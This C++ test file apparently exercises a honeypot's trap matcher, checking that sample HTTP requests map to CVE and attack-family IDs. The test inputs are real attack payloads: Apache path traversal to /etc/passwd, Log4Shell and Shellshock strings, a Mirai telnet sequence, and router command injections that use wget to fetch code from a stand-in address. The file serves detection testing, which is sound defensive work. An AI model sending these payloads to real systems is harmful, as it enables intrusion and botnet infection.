// Runs core/src/traps.cpp on the PC against the trap files in sdcard/, with sample
// attacks. Build and run: tests/run.sh. Exit code = number of failures.
#include "traps.h"
#include <string>
std::string SD_ROOT;
SDClass SD;
static int fails = 0;
// expect: a trap id that must be among the hits, or nullptr for "no trap at all".
static void check(const char *name, const char *req, const char *expect) {
  Request r; parseRequest(req, strlen(req), r);
  int hits[4]; int n = trapsMatch(r, hits, 4);
  std::string got; bool found = false;
  for (int i = 0; i < n; i++) { got += trapId(hits[i]); got += " "; found |= !strcmp(trapId(hits[i]), expect ? expect : ""); }
  bool ok = expect ? found : n == 0;
  if (!ok) fails++;
  printf("%s %-28s -> %s\n", ok ? "ok  " : "FAIL", name, n ? got.c_str() : "(none)");
}
int main(int argc, char **argv) {
  SD_ROOT = argc > 1 ? argv[1] : "sdcard";
  int n = trapsLoad(nullptr);
  if (n == 0) { printf("no traps under %s/cves\n", SD_ROOT.c_str()); return 1; }
  printf("loaded %d traps, %zu bytes\n", n, trapsMemory());
  check("Apache traversal", "GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1\r\nHost: x\r\n\r\n", "CVE-2021-41773");
  check("PHPUnit eval-stdin", "GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1\r\nHost: x\r\n\r\n", "CVE-2017-9841");
  check("Log4Shell in header", "GET / HTTP/1.1\r\nHost: x\r\nX-Api-Version: ${jndi:ldap://e/a}\r\n\r\n", "FAM-log4shell");
  check("Log4Shell mixed case", "GET /?q=${JNDI:ldap://e/a} HTTP/1.1\r\nHost: x\r\n\r\n", "FAM-log4shell");
  check("Shellshock", "GET /cgi-bin/test HTTP/1.1\r\nUser-Agent: () { :; }; /bin/bash -c id\r\n\r\n", "FAM-shellshock");
  check(".env probe", "GET /.env HTTP/1.1\r\nHost: x\r\n\r\n", "FAM-secrets");
  check("GPON router", "POST /GponForm/diag_Form?images/ HTTP/1.1\r\nHost: x\r\n\r\nXWebPageName=diag", "FAM-router-botnet");
  check("GPON command injection", "POST /GponForm/diag_Form?images/ HTTP/1.1\r\nHost: x\r\n\r\nXWebPageName=diag", "CVE-2018-10562");
  check("Huawei HG532 (37215)", "POST /ctrlt/DeviceUpgrade_1 HTTP/1.1\r\nHost: x\r\n\r\n<NewStatusURL>$(/bin/busybox wget -g 1.2.3.4 -l /tmp/x)</NewStatusURL>", "CVE-2017-17215");
  check("Realtek UPnP (52869)", "POST /picsdesc.xml HTTP/1.1\r\nSOAPAction: urn:schemas-upnp-org:service:WANIPConnection:1#AddPortMapping\r\n\r\n<NewInternalClient>`cd /var; wget http://1.2.3.4/x`</NewInternalClient>", "CVE-2014-8361");
  check("TR-064 NTP (7547)", "POST /UD/act?1 HTTP/1.1\r\nSOAPAction: urn:dslforum-org:service:Time:1#SetNTPServers\r\n\r\n<NewNTPServer1>`cd /tmp;wget http://x/1`</NewNTPServer1>", "CVE-2016-10372");
  check("GPON auth bypass", "GET /GponForm/diag_Form?images/ HTTP/1.1\r\nHost: x\r\n\r\n", "CVE-2018-10561");
  check("D-Link HNAP", "POST /HNAP1/ HTTP/1.1\r\nSOAPAction: \"http://purenetworks.com/HNAP1/GetDeviceSettings/`cd /tmp && wget x`\"\r\n\r\n", "CVE-2015-2051");
  check("Zyxel ViewLog", "POST /cgi-bin/ViewLog.asp HTTP/1.1\r\nHost: x\r\n\r\nremote_submit_Flag=1&remote_host=%3Bcd+%2Ftmp%3Bwget", "CVE-2017-18368");
  check("Tenda setUsbUnload", "POST /goform/setUsbUnload/.js HTTP/1.1\r\nHost: x\r\n\r\ndeviceName=%3Bwget%20x", "CVE-2020-10987");
  check("telnet busybox", "root\r\nenable\r\nsystem\r\nshell\r\nsh\r\n/bin/busybox MIRAI\r\n", "FAM-cmd-injection");
  check("NemesIIS exploit", "GET /(X(A))/:%E2%80%9D,1)%E2%80%A8/.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f/default.aspx/ssss/..?\\..\\..\\?x HTTP/1.1\r\nHost: x\r\n\r\n", "CVE-2026-142748");
  check("NemesIIS other payload", "GET /(X(1))/x%E2%80%A8y HTTP/1.1\r\nHost: x\r\n\r\n", "CVE-2026-142748");
  check("IIS cookieless traversal", "GET /(X(A))/abcdefgh/ssssss/..?abcdef123 HTTP/1.1\r\nHost: x\r\n\r\n", "CVE-2026-105519");
  check("plain root page", "GET / HTTP/1.1\r\nHost: x\r\nUser-Agent: Mozilla/5.0\r\n\r\n", nullptr);
  check("favicon", "GET /favicon.ico HTTP/1.1\r\nHost: x\r\n\r\n", nullptr);
  check("robots", "GET /robots.txt HTTP/1.1\r\nHost: x\r\n\r\n", nullptr);
  // Titles and replies are read back from the card by position: check a few.
  for (int i = 0; i < trapsCount(); i++) {
    const char *id = trapId(i);
    if (strcmp(id, "CVE-2021-41773") && strcmp(id, "CVE-2017-9841") && strcmp(id, "FAM-webshell")) continue;
    char title[64] = "", body[520] = ""; int status = 0;
    const bool ok = trapTitle(i, title, sizeof title) && title[0];
    const bool reply = trapResponse(i, status, body, sizeof body);
    if (!ok) fails++;
    printf("%s title %-15s \"%.40s\" reply=%s %d\n", ok ? "ok  " : "FAIL", id, title, reply ? "yes" : "no", status);
  }
  printf("traps from %s\n", trapsDir());
  printf("%d failed\n", fails);
  return fails;
}
